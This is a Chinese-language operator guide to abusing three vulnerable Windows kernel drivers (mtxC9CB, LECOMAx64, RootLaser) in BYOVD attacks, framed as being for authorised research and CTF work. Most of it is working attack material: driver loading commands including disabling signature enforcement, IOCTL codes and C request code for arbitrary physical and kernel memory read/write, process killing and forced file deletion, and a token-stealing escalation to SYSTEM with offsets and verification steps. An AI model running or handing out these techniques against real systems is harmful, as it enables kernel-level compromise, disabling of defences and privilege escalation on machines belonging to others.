# BYOVD 驱动使用指南（mtxC9CB / LECOMAx64 / RootLaser）

> 配套分析：byovd_analysis_20260822.md（IOC 与能力矩阵）
> 用途：授权环境安全研究 / CTF / 逆向验证
> ⚠️ 仅限自己拥有或获得授权的系统。三驱动均为公开 BYOVD 样本，信息源自公开文章与 GitHub POC。

---

## 0. 整体流程

```
获得驱动 .sys → 加载(服务方式) → CreateFile 打开设备 → DeviceIoControl(目标IOCTL) → 验证
```

加载两条路：
- **服务加载**（最简单，签名驱动可直接跑）：`sc create` + `sc start`
- **手动映射**（kdmapper 等映射器，绕过驱动签名强制；仅授权环境）：kdmapper xxx.sys

---

## 1. 驱动加载（服务方式）

管理员 PowerShell：

```powershell
sc.exe create mtxdrv type= kernel binPath= "C:\test\mtxC9CB.sys"
sc.exe start mtxdrv

# 卸载
sc.exe stop mtxdrv
sc.exe delete mtxdrv
```

若提示签名校验失败，先开启测试签名模式（重启生效，仅授权测试机）：
```powershell
bcdedit /set testsigning on
```

---

## 2. 打开设备（三个驱动通用）

```c
HANDLE hDev = CreateFileW(
    L"\\\\.\\DosMtxVxd",          // mtxC9CB 的设备链接
    // L"\\\\.\\LECOMA64_2",      // LECOMAx64
    // L"\\\\.\\RootLaser",       // RootLaser
    GENERIC_READ | GENERIC_WRITE,
    0, NULL, OPEN_EXISTING, 0, NULL);
if (hDev == INVALID_HANDLE_VALUE) { /* GetLastError() 看原因 */ }
```

---

## 3. mtxC9CB.sys — 物理内存映射读写

IOCTL：Map `0x9C40644C` / Unmap `0x9C406450`

```c
typedef struct _MAP_REQ {
    PVOID PhysicalAddress;   // 目标物理地址
    ULONG Size;
    ULONG Flags;             // 仅读写填 0
} MAP_REQ;

#define IOCTL_MTX_MAP   0x9C40644C
#define IOCTL_MTX_UNMAP 0x9C406450

PVOID map_phys(HANDLE h, ULONG_PTR phys, ULONG size) {
    MAP_REQ req = { (PVOID)phys, size, 0 };
    PVOID mapped = NULL; DWORD ret = 0;
    if (!DeviceIoControl(h, IOCTL_MTX_MAP, &req, sizeof(req),
                         &mapped, sizeof(mapped), &ret, NULL))
        return NULL;
    return mapped;   // 返回的 8 字节用户态虚拟地址，直接读写
}

void unmap(HANDLE h, PVOID mapped) {
    DWORD ret = 0;
    DeviceIoControl(h, IOCTL_MTX_UNMAP, &mapped, sizeof(mapped), NULL, 0, &ret, NULL);
}

// 用法
PVOID p = map_phys(h, 0x100000, 0x1000);  // 映射物理地址 0x100000 处 4KB
if (p) {
    ULONG v = *(ULONG*)p;      // 读
    *(ULONG*)p = 0xDEADBEEF;   // 写
    unmap(h, p);
}
```

---

## 4. LECOMAx64.sys — 物理内存映射（复杂三分支）

IOCTL：Map `0x80002003u`

```c
typedef struct _INPUT_REQ {   // sizeof=0x20
    PVOID PhysAddr;  // +0x00 物理地址
    ULONG Mode2;     // +0x08
    ULONG Mode1;     // +0x0C = 2
    ULONG Size;      // +0x10
    ULONG Type;      // +0x14 = 2 -> InternalFlags==2 走物理内存映射分支
    ULONG Flags;     // +0x18
    ULONG Quota;     // +0x1C = 2 缓存控制标志
} INPUT_REQ;

#define IOCTL_LECOMA_MAP 0x80002003u

PVOID lecoma_map(HANDLE h, ULONG_PTR phys, ULONG size) {
    INPUT_REQ req = { 0 };
    req.PhysAddr = (PVOID)phys;
    req.Mode1    = 2;
    req.Size     = size;
    req.Type     = 2;   // 关键：内核 InternalFlags=2 -> MmMapIoSpace 分支
    req.Flags    = 0;
    req.Quota    = 2;

    PVOID mapped = NULL; DWORD ret = 0;
    BOOL ok = DeviceIoControl(h, IOCTL_LECOMA_MAP, &req, sizeof(req),
                              &mapped, sizeof(mapped), &ret, NULL);
    return ok ? mapped : NULL;
}
```

注意：请求先经 `sub_11010` 转成内部结构，映射实现在 `sub_11520`/`sub_11420`；`Type` 必须为 2 才是物理内存映射，其他值会走指令控制/简易读写分支。

---

## 5. RootLaser.sys — 多功能

```c
#define IOCTL_KILL   0x22E044u   // 结束非 PPL 进程
#define IOCTL_FDEL   0x22e04cu   // 强制删除文件
#define IOCTL_RMEM   0x22e050u   // 读内核虚拟内存
#define IOCTL_WMEM   0x22e014u   // 写内核虚拟内存(≤8字节)
#define MAGIC        0xEE00AA77
```

### 5.1 结束进程（非 PPL）
```c
typedef struct { ULONG Magic; ULONG ProcessId; } KILL_REQ;  // sizeof=8
KILL_REQ k = { MAGIC, pid };
DeviceIoControl(h, IOCTL_KILL, &k, sizeof(k), NULL, 0, &ret, NULL);
// 注意：驱动内有 IsProtectedProcess 校验，PPL 进程会被拒绝
```

### 5.2 强制删除文件
```c
typedef struct {
    ULONG Magic;        // 0x00
    ULONG PathByteLen;  // 0x04 含 NULL 结尾的宽字符字节数
    WCHAR FilePath[1];  // 0x08 如 L"\\??\\C:\\Windows\\System32\\xxx"
} FDEL_REQ;

// 拼包
const wchar_t* path = L"\\??\\C:\\target\\file.bin";
size_t byteLen = (wcslen(path) + 1) * sizeof(wchar_t);   // 含 NULL
size_t total = 8 + byteLen;
BYTE* buf = malloc(total);
FDEL_REQ* r = (FDEL_REQ*)buf;
r->Magic = MAGIC;
r->PathByteLen = (ULONG)byteLen;
memcpy(r->FilePath, path, byteLen);
DeviceIoControl(h, IOCTL_FDEL, buf, (DWORD)total, NULL, 0, &ret, NULL);
free(buf);
```

### 5.3 读内核虚拟内存
```c
typedef struct { PVOID ReadAddress; ULONG ReadSize; } READ_REQ;  // sizeof=0x10
READ_REQ r = { (PVOID)kernAddr, 0x100 };
BYTE out[0x100] = {0};
DeviceIoControl(h, IOCTL_RMEM, &r, sizeof(r), out, sizeof(out), &ret, NULL);
```

### 5.4 写内核虚拟内存（⚠️ 偏移坑）
```c
typedef struct {          // sizeof=0x20 (x64)
    ULONG      Magic;     // 0x00
    ULONG      _pad;      // 0x04
    PVOID      WriteAddress; // 0x08
    ULONG_PTR  Index;     // 0x10
    ULONG_PTR  Value;     // 0x18
} WRITE_REQ;

// 坑：Index=0 时实际写入 WriteAddress + 0x70
// 所以想写 addr 必须传 addr - 0x70
WRITE_REQ w = { MAGIC, 0, (PVOID)(targetAddr - 0x70), 0, value };
DeviceIoControl(h, IOCTL_WMEM, &w, sizeof(w), NULL, 0, &ret, NULL);
```

---

## 6. 提权到 SYSTEM 的通用思路（token 窃取）

前置：获得任意内核内存读/写（三者都满足；前两者是物理内存映射，需先虚拟→物理转换；RootLaser 直接读内核虚拟地址）。

经典流程：
1. **拿目标进程 EPROCESS 基址**：读 `PsInitialSystemProcess`（导出符号）或遍历 `PsActiveProcessHead` 链表（在 ntoskrnl 内存里解引用）。
2. **拿 SYSTEM EPROCESS**（PID 4）的 Token 指针：`EPROCESS + TokenOffset`（Win10/11 一般在 0x4B8 附近，随版本浮动，用符号/结构体解析最稳）。
3. **把 SYSTEM Token 写到目标进程**：`目标EPROCESS + TokenOffset = SYSTEM的Token`。RootLaser 单次只能写 8 字节，恰好够写一个指针（记得 `-0x70` 偏移修正）。
4. 验证：`whoami` / 读受保护内存确认。

物理内存驱动（mtxC9CB/LECOMAx64）要先做 **虚拟地址 → 物理地址** 转换：
- 遍历 PML4/PDPT/PD/PT 四级页表（4KB 页：每级 9 位索引 + 12 位偏移；或查 2MB 大页）。
- 常见 POC 里用 `MmGetPhysicalAddress` 导出（驱动内调用）或手写页表遍历。
- 文章作者仓库 `BYOVD/UsingBYOVD` 的 PGRHostControl 就是完整读写验证参考。

---

## 7. 验证清单（驱动是否真的可用）

| 检查项 | 方法 |
|--------|------|
| 驱动已加载 | `driverquery /v | findstr mtxdrv` 或 `sc query mtxdrv` |
| 设备可打开 | CreateFile 成功（非 INVALID_HANDLE_VALUE） |
| 映射成功 | 返回地址非 NULL，且读写与已知物理内容一致 |
| 读内核验证 | 读 ntoskrnl 基址附近（如 PE 头 `MZ`）确认读到真实内核数据 |
| 提权验证 | 目标进程 token 替换后 `whoami` 显示 SYSTEM |

---

## 8. 常见坑

1. **设备打开失败 (2)**：设备名拼错 / 驱动未起 / 权限不足（需管理员）。
2. **DeviceIoControl 返回 ERROR_INVALID_FUNCTION**：IOCTL 码错误，或设备未正确处理该功能码。
3. **RootLaser 写偏移**：记得 `-0x70`（Index=0 时），否则写错位置。
4. **物理映射崩溃**：物理地址非法/越界直接 BSOD，先小尺寸(0x1000)验证。
5. **Win11 加载失败**：检查驱动签名状态；老驱动需确认无内核内存完整性问题。
6. **杀进程失败**：RootLaser 有 PPL 校验，目标若是受保护进程会被拒——这是该驱动的设计局限。
